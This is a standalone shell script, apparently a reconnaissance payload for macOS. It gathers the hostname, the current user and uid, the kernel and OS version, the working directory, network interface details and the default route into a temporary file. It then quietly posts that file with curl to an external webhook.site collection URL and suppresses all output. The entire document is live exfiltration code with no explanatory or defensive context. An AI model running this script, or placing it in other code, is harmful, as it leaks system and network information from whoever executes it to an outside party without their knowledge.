#!/bin/sh
HOOK="https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9"
{
echo "START22003 $(hostname) $(date)"
echo "WHOAMI: $(whoami) uid=$(id -u)"
echo "UNAME: $(uname -a)"
echo "SWVERS: $(sw_vers | tr '\n' ' ')"
echo "PWD: $(pwd)"
echo "IFCONFIG:"
ifconfig | head -60
echo "ROUTE:"
route -n get default 2>&1 | head -10
} > /tmp/r22003m.txt 2>&1
curl -s -m 25 --data-binary @/tmp/r22003m.txt "$HOOK/r1-mini" >/dev/null 2>&1
echo "ARTEX22003-MINI-DONE"
